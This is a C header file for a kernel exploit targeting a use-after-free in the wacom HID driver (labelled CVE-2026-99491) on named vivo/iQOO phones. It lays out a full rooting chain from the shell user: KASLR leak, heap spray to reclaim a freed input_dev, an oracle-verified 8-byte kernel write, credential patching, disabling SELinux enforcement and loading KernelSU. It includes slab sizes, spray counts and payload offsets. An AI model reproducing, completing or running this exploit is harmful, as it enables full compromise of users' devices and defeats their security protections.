/*
 * CVE-2026-99491 - wacom HID sibling touch_input UAF -> 8-byte kernel write.
 *
 * Target : vivo/iQOO PD2352 (Z9 Turbo) and PD2507 (Z10 Turbo+)
 * Kernel : 6.1.57 / 6.1.124 / 6.1.145 / 6.6.127, one profile each
 * SELinux: Enforcing, entered as u:r:shell:s0 uid 2000
 *
 * Structure follows timer-native: one small header, one target-<release>.h,
 * one binary per profile, and a single store primitive every caller shares.
 *
 * Modes
 *   probe   read-only readiness check
 *   leak    KASLR slide only, no UAF
 *   write   UAF bootstrap + one oracle-verified store into sysctl_bootid
 *   run     full chain: cred patch, selinux window, ksud late-load
 *   wait    internal: the exec child
 */
#ifndef WACOM99491_H
#define WACOM99491_H

#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/inotify.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TRACE "/sys/kernel/tracing"

/* Per-build target values; build.cmd selects target-<release>.h. */
#include "target.h"

#define WACOM_VID 0x056a
#define PAIR_PHYS "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD "wacom-pair-pad"

/* input_dev is kmalloc-2k, so the slab hands out 2048.  The per-target header
 * sets the exact sizeof for its kernel (1616 on 6.1, 1632 on 6.6); the spray
 * payload is 1664 bytes so its kmalloc()-2048 object fills the freed chunk.
 * These two numbers are the oracle keys: nothing else in this window
 * allocates the input_dev size and 2048 at the same call site. */
#ifndef DEV_ALLOC_REQ
#define DEV_ALLOC_REQ 1616ULL
#endif
#ifndef DEV_ALLOC_SIZE
#define DEV_ALLOC_SIZE 2048ULL
#endif
#ifndef SPRAY_LEN
#define SPRAY_LEN 1664UL
#endif
#define SPRAY_DEFAULT 4096
#define SPRAY_PAIRS 24

/* securebits is the one cred field the 6.1 profiles do not define; 6.6 moved
 * it from 0x24 to 0x28, so target-6.6.127.h overrides this. */
#ifndef CRED_SECUREBITS
#define CRED_SECUREBITS 0x24U
#endif

/* SELinux window shape.  On 6.1 a zero word at selinux_state-7 ends exactly
 * on enforcing; checkreqprot and initialized (+2) are outside the store and
 * stay untouched, so initialized remains 1.  On 6.6 checkreqprot is gone and
 * initialized moved to +1, whose bit 0 is the "policy loaded" check; the
 * target therefore uses the EV_PWR chain to write a custom word at state-1. */
#ifndef SELINUX_WINDOW_BACK
#define SELINUX_WINDOW_BACK 7
#endif
#ifndef SELINUX_WINDOW_SYN_ZERO
#define SELINUX_WINDOW_SYN_ZERO 1
#endif
#ifndef SELINUX_WINDOW_VIA_CHAIN
#define SELINUX_WINDOW_VIA_CHAIN 0
#endif
#ifndef SELINUX_WINDOW_CODE
#define SELINUX_WINDOW_CODE 0x0001U
#endif

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

/* The child's self-reported status.  Sending this over the pipe is the
 * timer-native contract and avoids depending on /proc/<pid>/status, whose
 * Uid: line is gated by ptrace_may_access() for a uid-2000 reader.
 *
 * The capability check is intentionally not done here: /proc/self/status
 * reads CapBnd from real_cred, which can differ from the cred object the
 * parent patched.  The staged script re-reads its own status after execve()
 * and chooses the full-cap or fallback path there. */
struct child_report {
    int magic;
    int uid, euid;
};

/*
 * Full-capability chain payload layout inside the anchor's uhid input_buf.
 * The anchor is a wacom touch device whose input_buf data is rewritten
 * verbatim by every UHID_INPUT2; the fake handle/handler/device live there.
 */
#define CHAIN_H_OFF      0x200U
#define CHAIN_P_OFF      0x280U
#define CHAIN_D_OFF      0x320U
#define CHAIN_E_OFF      0x980U

int chain_anchor_create(int *fd_out, unsigned long long *base_out);
int chain_fill_anchor(int fd, unsigned long long base,
                      unsigned long long slide, unsigned long long target,
                      unsigned int code, unsigned int value);
int chain_store_word(unsigned long long target, unsigned int code,
                     unsigned int value, unsigned long long slide, int spray);
int chain_set_bset(unsigned long long cred, unsigned long long slide, int spray);

/* How long a uhid device may take to bind.  The input_dev is allocated by
 * uhid_device_add_worker on a kworker, so the node appearing is what proves
 * the worker already ran. */
#define PAIR_BIND_MS 3000

int now_ms(void);
void wlog(const char *fmt, ...);
int wr_file(const char *path, const char *data);
int rd_file(const char *path, char *out, size_t cap);
long rd_num(const char *path);
unsigned u32le(const unsigned char *b, size_t o);
unsigned long long u64le(const unsigned char *b, size_t o);
static inline void pin_cpu(int cpu)
{
    cpu_set_t s;

    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    (void)sched_setaffinity(0, sizeof(s), &s);
}
static inline int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/* Data-region bounds are LINK-TIME addresses, so the runtime target has the
 * slide removed before the comparison.  Comparing a runtime address with
 * link-time bounds rejects every valid target as soon as KASLR moves the
 * kernel, which it always does. */
static inline int is_writable(unsigned long long runtime, unsigned long long slide)
{
#if defined(TARGET_BOUNDS_LO)
    unsigned long long link = runtime - slide;

    return link >= TARGET_BOUNDS_LO && link < TARGET_BOUNDS_HI;
#else
    (void)runtime;
    (void)slide;
    return 1;
#endif
}

/* Run completion file, written once by the app's launcher. */
extern const char *g_completion_path;
extern int g_run_finished;
void finish_run(void);

/* trace.c */
void ring_grow(int kb);
void ring_restore(void);
int trace_enable(void);
void trace_start(void);
void trace_on(void);
void trace_stop(void);
long trace_read(int cpu, unsigned char *buf, size_t cap);
long trace_read_all(unsigned char *buf, size_t cap);
void trace_reset(void);
unsigned long long calibrate_slide(int cpu, unsigned char *raw, size_t cap);
#define MAX_DEV_CANDS 16

int oracle_find_cands(const unsigned char *b, size_t n,
                      unsigned long long *out, int max);
unsigned long long oracle_find_reclaimed(const unsigned char *b, size_t n,
                                         const unsigned long long *cands, int ncand);
int oracle_spray_hit(const unsigned char *b, size_t n, unsigned long long dev);
int scan_uhid_dev(const unsigned char *b, size_t n, int pid,
                  unsigned long long *out);

extern int g_verbose;

/* uaf.c */
int spray_setup(void);
void spray_release(void);
int wacom_touch_create(int *touch_fd, char *touch_node, size_t node_sz);
int wacom_pad_create(int *pad_fd);
int find_touch_node(const char before[][16], int nbefore,
                    char *out, size_t outsz, long timeout_ms);
int touch_hold(const char *node);
int wacom_pad_mute(int pad_fd);
int uhid_destroy(int fd);
/* Create the pair, hold the touch evdev, free the touch input_dev and spray a
 * fake device at `target`.  Returns the touch pointer the oracle confirmed, or
 * 0 when the reclaim could not be proved (nothing is fired in that case). */
unsigned long long uaf_arm(unsigned long long target, int syn_zero, int spray_count);
/* Fire the pad report of an armed pair.  Only call with a confirmed arm. */
int uaf_fire(void);
void uaf_disarm(void);
/* How many times a single store is attempted before it is reported failed.
 * Each attempt is oracle-gated, so a retry is never a blind write. */
#define STORE_ATTEMPTS 3

/* One complete, oracle-verified 8-byte store. */
int write_store(unsigned long long target, int syn_zero, int spray_count);
int write_store_retry(unsigned long long target, int syn_zero, int spray,
                      const char *what);

/* cred.c */
int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task);
int patch_cred(unsigned long long cred, int spray);

/* ksu.c */
int ksu_late_load(void);
int ksu_write_script(void);
void ksu_cleanup(void);

/* vr.c */
int vr_disarm(unsigned long long task, unsigned long long slide, int spray);
void safemode_disable(void);

/* selinux.c */
int selinux_window_target(unsigned long long slide, unsigned long long *out);
int selinux_window_store(unsigned long long slide, int spray);

#endif /* WACOM99491_H */
